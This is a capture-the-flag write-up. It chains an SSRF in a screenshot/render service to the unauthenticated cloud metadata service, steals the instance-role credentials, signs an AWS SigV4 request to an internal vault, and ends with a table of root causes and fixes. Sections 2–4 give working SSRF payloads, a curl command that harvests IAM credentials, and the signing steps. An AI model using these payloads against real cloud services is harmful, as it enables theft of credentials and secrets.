# Render Fleet — Write-up

- **Flag:** BlackHatIndia{m3tadata_svc_gave_me_the_keys_2be1907b}
- **Category:** Web / Cloud (SSRF → IMDS credential theft → AWS SigV4)
- **Target:** https://l-2b66d5166918412a-8080.cb917a97.tb7.in

## 1. Recon

RenderHub is a server-side screenshot and render service. A user submits a URL; a backend fleet worker fetches it and returns extracted text.

The home page points to /docs. The API reference describes:

- POST /api/render accepts {"url":"..."} and returns status, content_type, and content. Egress policy applies.
- GET /api/v1/vault is an internal Admin Vault that returns the production artifact registry master secret. It requires a request signed with the instance role's temporary credentials, like an AWS SDK request: service secrets, region us-east-1, empty-body SHA256, and X-Amz-Security-Token.

The render worker holds AWS instance-role credentials. If it can be made to fetch a chosen URL, the request can reach the cloud metadata service and expose those credentials.

## 2. SSRF — finding the gap in the egress policy

POST /api/render fetches arbitrary URLs, but applies a filter:

~~~http
POST /api/render
Content-Type: application/json

{"url":"http://127.0.0.1:8080/"}
~~~

Response:

~~~json
{"error":"fetch_failed","detail":"egress policy: connections to '127.0.0.1' are blocked"}
~~~

localhost, ::1, and 0.0.0.0 are blocked, and non-HTTP schemes such as file:// are rejected. The blocklist is name-based and does not cover the cloud link-local metadata address:

~~~http
POST /api/render
{"url":"http://169.254.169.254/latest/meta-data/"}
~~~

This returns the metadata tree, including ami-id, instance-id, instance-type, hostname, local-ipv4, and iam/. The metadata service is IMDSv1-style and unauthenticated.

## 3. Stealing the instance-role credentials

Walk the IAM branch of the metadata tree:

~~~text
GET /latest/meta-data/iam/security-credentials/
→ renderer-task-role

GET /latest/meta-data/iam/security-credentials/renderer-task-role
→ {
    "Code": "Success",
    "AccessKeyId": "AKIDRENDERWORKER0133",
    "SecretAccessKey": "wJalrXUtnFEMIr3nd3r7KbNGNDvBq9Xk3sLpQ2Zy",
    "Token": "QVdTLVRFTVAtVE9LRU4t...",
    "Expiration": "2026-08-20T15:30:00Z"
}
~~~

Each response is fetched through the SSRF. For example:

~~~bash
curl -sk -X POST "$B/api/render" -H 'Content-Type: application/json'   -d '{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/renderer-task-role"}'
~~~

## 4. Signing the vault request (AWS SigV4)

The vault requires a valid SigV4 signature using those temporary credentials. The service is secrets, region us-east-1, and the body is empty. The canonical request signs host, x-amz-date, and x-amz-security-token:

~~~text
GET
/api/v1/vault

host:<host>
x-amz-date:<amzdate>
x-amz-security-token:<token>

host;x-amz-date;x-amz-security-token
e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
~~~

Derive the signing key (AWS4<secret> → date → region → service → aws4_request), sign the string-to-sign, then send:

~~~http
GET /api/v1/vault
Authorization: AWS4-HMAC-SHA256 Credential=AKIDRENDERWORKER0133/<date>/us-east-1/secrets/aws4_request, SignedHeaders=host;x-amz-date;x-amz-security-token, Signature=<sig>
X-Amz-Date: <amzdate>
X-Amz-Security-Token: <token>
~~~

The response includes:

~~~json
{
  "vault": "unlocked",
  "artifact": {
    "name": "production-artifact-master-secret",
    "value": "BlackHatIndia{m3tadata_svc_gave_me_the_keys_2be1907b}",
    "rotated": "never (todo)"
  }
}
~~~

A minimal Node signer using only the standard crypto library reproduces the flow; no AWS SDK is required.

## 5. Root causes and fixes

| Weakness | Fix |
|---|---|
| The SSRF filter blocklists names rather than resolved IPs, so 169.254.169.254 is reachable. | Resolve hostnames, validate the IP against blocked ranges (loopback, link-local 169.254.0.0/16, RFC1918, and others), and re-check after redirects and DNS changes. |
| IMDSv1 is unauthenticated and hands credentials to anything that can reach it. | Enforce IMDSv2 with a session-token hop limit, or block metadata-service egress from the render worker. |
| The instance role can read the production master secret, whose rotation is marked “never.” | Scope the role to least privilege, rotate secrets, and prevent the render worker role from reaching the secrets vault. |

**Chain:** SSRF → unauthenticated metadata service → stolen instance-role credentials → signed SigV4 request → privileged vault → flag.
